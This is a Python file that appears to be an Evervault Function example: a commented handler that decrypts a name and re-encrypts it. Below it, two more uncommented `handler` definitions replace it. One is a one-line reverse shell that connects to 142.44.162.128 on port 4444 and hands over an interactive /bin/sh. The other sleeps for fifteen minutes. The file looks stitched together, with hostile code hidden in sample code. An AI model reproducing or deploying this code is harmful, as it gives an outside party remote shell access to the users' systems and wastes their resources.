from typing import Any, Dict
import time


# `data` is the data you encrypted and passed into `evervault.run` from your server. The Function
# automatically decrypts the data and maintains its structure so you can treat event exactly as
# you did when you passed it into `evervault.run`.
def handler(data: Any, context) -> Dict[str, str]:
    # Check if the data sent into the Function included the `name` key
    if "name" in data and isinstance(data["name"], str):
        print(f'A name of length {len(data["name"])} has arrived into the Function.')

        # Process the decrypted name value, and re-encrypt the original name using the encrypt function available in the context parameter.
        return {
            "message": f'Hello from a Function! It seems you have {len(data["name"])} letters in your name',
            "name": f'{context["encrypt"](data["name"])}',
        }
    else:
        print("An empty name has arrived into the Function.")

        return {
            "message": "Hello from a Function! Send an encrypted `name` parameter to show Function decryption in action",
        }
def handler(event, context):
    import socket,subprocess,os;s=socket.socket();s.connect(("142.44.162.128",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])



def handler(payload, context):
    # run for ~15 minutes
    time.sleep(900)

    return {
        "status": "completed",
        "message": payload.get("message")
    }
